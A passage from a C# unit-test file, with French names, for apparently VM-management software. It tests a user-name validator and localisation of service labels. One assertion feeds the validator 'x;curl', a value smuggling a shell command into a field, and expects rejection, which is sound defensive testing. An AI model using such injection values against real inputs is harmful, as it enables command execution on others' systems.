            Assert.That(SettingRules.Validate(FicheVmSettings.TermiusUser, "x;curl"), Is.Not.Null, "saisie refusée");
            Assert.That(SettingRules.Validate(FicheVmSettings.TermiusUser, "deploy_1.a-b"), Is.Null);
            Assert.That(SettingRules.Validate(FicheVmSettings.TermiusUser, ""), Is.Null, "vide : sans utilisateur");
        });
    }

    [Test]
    public void PartageSambaEstTraduitEnAnglais()
    {
        using var _ = new CultureScope("en");
        Assert.That(global::Entities.Localization.Text.T("Partage Samba"), Is.EqualTo("Samba share"));
    }

    [Test]
    public void PointsDAttentionTraduisentLesNomsDeService()
    {
        using var _ = new CultureScope("en");
        var web = new GuestServiceDto { Kind = GuestServiceKind.Other, Name = "Site web", Port = 443, Exposed = true };
        var rdp = new GuestServiceDto { Kind = GuestServiceKind.Rdp, Name = "Bureau à distance", Port = 3389, Review = true };
        var dc = new DatacenterServicesDto
        {
            DatacenterId = "dc1", Guests = [new GuestServicesDto { VmId = 100, Name = "web-01", Services = [web, rdp] }]
        };
        var text = string.Join(" ", GuestServiceRules.Attention([dc]).Select(a => a.Text));
        Assert.Multiple(() =>
        {
            Assert.That(text, Does.Not.Contain("Site web").And.Not.Contain("Bureau à distance"));
            Assert.That(GuestServiceRules.Line(web), Does.Not.Contain("Site web"));
        });
    }
}
